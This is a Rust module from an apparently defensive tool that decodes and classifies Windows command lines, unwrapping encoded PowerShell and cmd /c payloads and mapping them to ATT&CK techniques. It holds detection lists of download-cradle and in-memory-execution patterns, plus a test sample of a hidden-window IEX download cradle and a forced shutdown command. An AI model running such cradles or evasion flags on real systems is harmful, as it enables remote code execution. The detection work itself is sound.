//! Command-line decoding and lightweight intent analysis.
//!
//! Ported in spirit from wymcmd's `CommandLineDecoder`: the raw command line is what
//! Windows recorded, but the interesting part is often one layer down - a base64
//! `-EncodedCommand`, a `cmd /c` wrapper, or a download cradle. Nothing here executes
//! anything; it only turns text into more text and attaches the reasons a security
//! reader would want.

use std::path::Path;

#[derive(Clone, Debug, Default)]
pub struct Analysis {
    /// Baseline interpreter, if the command starts with a known one.
    pub interpreter: Option<String>,
    /// Decoded script or unwrapped `cmd /c` payload.
    pub decoded: Option<String>,
    /// Notable flags worth showing next to the command.
    pub flags: Vec<String>,
    /// Short reason keys used by the risk scorer and UI.
    pub reasons: Vec<&'static str>,
    /// MITRE ATT&CK identifiers the command line already establishes.
    pub techniques: Vec<(&'static str, &'static str)>,
}

/// Split a Windows command line into arguments, respecting double quotes.
pub fn split_args(cmd: &str) -> Vec<String> {
    let mut args = Vec::new();
    let mut current = String::new();
    let mut quoted = false;
    for ch in cmd.chars() {
        match ch {
            '"' => quoted = !quoted,
            c if c.is_whitespace() && !quoted => {
                if !current.is_empty() {
                    args.push(std::mem::take(&mut current));
                }
            }
            c => current.push(c),
        }
    }
    if !current.is_empty() {
        args.push(current);
    }
    args
}

fn basename(value: &str) -> String {
    Path::new(value)
        .file_name()
        .map(|n| n.to_string_lossy().into_owned())
        .unwrap_or_else(|| value.to_string())
}

fn interpreter_name(arg0: &str) -> Option<String> {
    let name = basename(arg0).to_ascii_lowercase();
    let name = name.strip_suffix(".exe").unwrap_or(&name).to_string();
    const KNOWN: &[&str] = &[
        "powershell",
        "pwsh",
        "cmd",
        "wscript",
        "cscript",
        "mshta",
        "rundll32",
        "regsvr32",
        "certutil",
        "bitsadmin",
        "installutil",
        "msbuild",
        "wmic",
        "forfiles",
        "odbcconf",
        "pcalua",
        "regasm",
        "regsvcs",
        "msiexec",
        "conhost",
    ];
    if KNOWN.contains(&name.as_str()) {
        Some(name)
    } else {
        None
    }
}

fn is_lolbin(name: &str) -> bool {
    matches!(
        name,
        "wscript"
            | "cscript"
            | "mshta"
            | "rundll32"
            | "regsvr32"
            | "certutil"
            | "bitsadmin"
            | "installutil"
            | "msbuild"
            | "odbcconf"
            | "pcalua"
            | "regasm"
            | "regsvcs"
    )
}

fn decode_text(bytes: &[u8]) -> String {
    // PowerShell -EncodedCommand is UTF-16LE. Anything else is most likely UTF-8.
    if bytes.len() % 2 == 0 && !bytes.is_empty() {
        let units: Vec<u16> = bytes
            .chunks_exact(2)
            .map(|c| u16::from_le_bytes([c[0], c[1]]))
            .collect();
        let printable = units
            .iter()
            .filter(|u| **u == 9 || **u == 10 || **u == 13 || (32..127).contains(*u))
            .count();
        if printable * 10 >= units.len() * 8 {
            return String::from_utf16_lossy(&units);
        }
    }
    String::from_utf8_lossy(bytes).into_owned()
}

/// Minimal standard-alphabet base64 decoder. Hand-rolled to keep the crate dependency-light.
fn b64_decode(input: &str) -> Option<Vec<u8>> {
    let mut out = Vec::with_capacity(input.len() * 3 / 4);
    let mut buffer: u32 = 0;
    let mut bits: u32 = 0;
    let mut seen = false;
    for byte in input.bytes() {
        let value = match byte {
            b'A'..=b'Z' => byte - b'A',
            b'a'..=b'z' => byte - b'a' + 26,
            b'0'..=b'9' => byte - b'0' + 52,
            b'+' | b'-' => 62,
            b'/' | b'_' => 63,
            b'=' | b'\r' | b'\n' | b' ' | b'\t' => continue,
            _ => return None,
        } as u32;
        seen = true;
        buffer = (buffer << 6) | value;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push((buffer >> bits) as u8);
            buffer &= (1u32 << bits) - 1;
        }
    }
    if seen { Some(out) } else { None }
}

fn push_unique<'a>(list: &mut Vec<&'a str>, value: &'a str) {
    if !list.contains(&value) {
        list.push(value);
    }
}

/// Decode and classify a command line. Returns an empty analysis for blank input.
pub fn analyze(cmd: &str) -> Analysis {
    let mut analysis = Analysis::default();
    if cmd.trim().is_empty() {
        return analysis;
    }

    let args = split_args(cmd);
    let Some(first) = args.first() else {
        return analysis;
    };
    let interpreter = interpreter_name(first);
    analysis.interpreter = interpreter.clone();
    let lower = cmd.to_ascii_lowercase();
    let interp = interpreter.as_deref().unwrap_or("");

    // Notable flags.
    if lower.contains("-executionpolicy bypass")
        || lower.contains("-ep bypass")
        || lower.contains("-exec bypass")
    {
        analysis.flags.push("-ExecutionPolicy Bypass".into());
        push_unique(&mut analysis.reasons, "policy_bypass");
    }
    if lower.contains("-windowstyle hidden") || lower.contains("-w hidden") {
        analysis.flags.push("hidden window".into());
        push_unique(&mut analysis.reasons, "hidden_interpreter");
    }
    if lower.contains("-noprofile") || lower.contains("-nop") {
        analysis.flags.push("-NoProfile".into());
    }
    if lower.contains("-noninteractive") || lower.contains("-noni") {
        analysis.flags.push("-NonInteractive".into());
    }

    // Encoded command (PowerShell only). The token may be `-e`, `-enc`, `-ec`,
    // `-encodedcommand`; the next argument is the base64 payload.
    if interp == "powershell" || interp == "pwsh" {
        for (index, arg) in args.iter().enumerate() {
            let flag = arg.to_ascii_lowercase();
            let is_encoded = matches!(
                flag.as_str(),
                "-encodedcommand" | "-encoded" | "-enc" | "-ec" | "-e"
            );
            if !is_encoded {
                continue;
            }
            if let Some(payload) = args.get(index + 1) {
                if let Some(bytes) = b64_decode(payload) {
                    let text = decode_text(&bytes);
                    let trimmed = text.trim();
                    if !trimmed.is_empty()
                        && trimmed.chars().filter(|c| !c.is_control()).count() > 0
                    {
                        analysis.decoded = Some(trimmed.to_string());
                        analysis.flags.push("encoded command".into());
                        push_unique(&mut analysis.reasons, "encoded_command");
                    }
                }
            }
            break;
        }
    }

    // cmd /c or /k wrapper: show what the shell was actually told to run.
    if interp == "cmd" {
        if let Some(pos) = args
            .iter()
            .position(|a| a.eq_ignore_ascii_case("/c") || a.eq_ignore_ascii_case("/k"))
        {
            let inner = args[pos + 1..].join(" ");
            if !inner.trim().is_empty() {
                analysis.decoded = Some(inner.trim().to_string());
                analysis.flags.push(args[pos].clone());
                push_unique(&mut analysis.reasons, "cmd_wrapper");
            }
        }
    }

    // Download cradles.
    let download_patterns = [
        "downloadstring",
        "downloadfile",
        "downloaddata",
        "invoke-webrequest",
        "iwr ",
        "invoke-restmethod",
        "start-bitstransfer",
        "net.webclient",
        "webclient",
        "certutil -urlcache",
        "certutil -decode",
        "bitsadmin /transfer",
        "wget ",
        "curl ",
        "http://",
        "https://",
    ];
    if download_patterns.iter().any(|p| lower.contains(p)) {
        push_unique(&mut analysis.reasons, "download_cradle");
    }

    // In-memory execution / obfuscation.
    let memory_patterns = [
        "invoke-expression",
        "iex ",
        "iex(",
        "frombase64string",
        "[scriptblock]",
        "system.reflection.assembly",
        ".load(",
        "-bxor",
        "-join",
        "memorystream",
        "gzipstream",
        "deflatestream",
    ];
    if memory_patterns.iter().any(|p| lower.contains(p)) {
        push_unique(&mut analysis.reasons, "in_memory");
    }

    if is_lolbin(interp) {
        push_unique(&mut analysis.reasons, "lolbin");
    }
    if lower.contains("wmic process call create") || lower.contains("mshta http") {
        push_unique(&mut analysis.reasons, "lolbin");
    }

    // ATT&CK techniques already visible in the text.
    let mut tech = Vec::new();
    let add =
        |list: &mut Vec<(&'static str, &'static str)>, id: &'static str, name: &'static str| {
            if !list.iter().any(|(known, _)| *known == id) {
                list.push((id, name));
            }
        };
    if analysis.reasons.contains(&"encoded_command") || analysis.reasons.contains(&"in_memory") {
        add(&mut tech, "T1027", "Obfuscated Files or Information");
    }
    if interp == "powershell" || interp == "pwsh" {
        add(&mut tech, "T1059.001", "PowerShell");
    }
    if analysis.reasons.contains(&"download_cradle") {
        add(&mut tech, "T1105", "Ingress Tool Transfer");
    }
    if analysis.reasons.contains(&"lolbin") {
        add(&mut tech, "T1218", "System Binary Proxy Execution");
    }
    if analysis.reasons.contains(&"hidden_interpreter") {
        add(&mut tech, "T1564.003", "Hidden Window");
    }
    analysis.techniques = tech;

    analysis
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn decodes_utf16_encoded_command() {
        let script = "Start-Sleep -Seconds 1";
        let bytes: Vec<u8> = script
            .encode_utf16()
            .flat_map(|u| u.to_le_bytes())
            .collect();
        let encoded = base64_for_test(&bytes);
        let analysis = analyze(&format!(
            "powershell.exe -NoProfile -EncodedCommand {encoded}"
        ));
        assert_eq!(analysis.decoded.as_deref(), Some(script));
        assert!(analysis.reasons.contains(&"encoded_command"));
    }

    #[test]
    fn unwraps_cmd_c() {
        let analysis = analyze("cmd.exe /c shutdown /r /f /t 0");
        assert_eq!(analysis.decoded.as_deref(), Some("shutdown /r /f /t 0"));
        assert!(analysis.reasons.contains(&"cmd_wrapper"));
    }

    #[test]
    fn spots_download_cradle() {
        let analysis = analyze(
            "powershell -w hidden IEX (New-Object Net.WebClient).DownloadString('http://x/y')",
        );
        assert!(analysis.reasons.contains(&"download_cradle"));
        assert!(analysis.reasons.contains(&"in_memory"));
        assert!(analysis.reasons.contains(&"hidden_interpreter"));
    }

    fn base64_for_test(bytes: &[u8]) -> String {
        const TABLE: &[u8; 64] =
            b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let mut out = String::new();
        for chunk in bytes.chunks(3) {
            let [a, b, c] = [
                chunk[0],
                *chunk.get(1).unwrap_or(&0),
                *chunk.get(2).unwrap_or(&0),
            ];
            out.push(TABLE[(a >> 2) as usize] as char);
            out.push(TABLE[(((a & 0x03) << 4) | (b >> 4)) as usize] as char);
            out.push(if chunk.len() > 1 {
                TABLE[(((b & 0x0f) << 2) | (c >> 6)) as usize] as char
            } else {
                '='
            });
            out.push(if chunk.len() > 2 {
                TABLE[(c & 0x3f) as usize] as char
            } else {
                '='
            });
        }
        out
    }
}
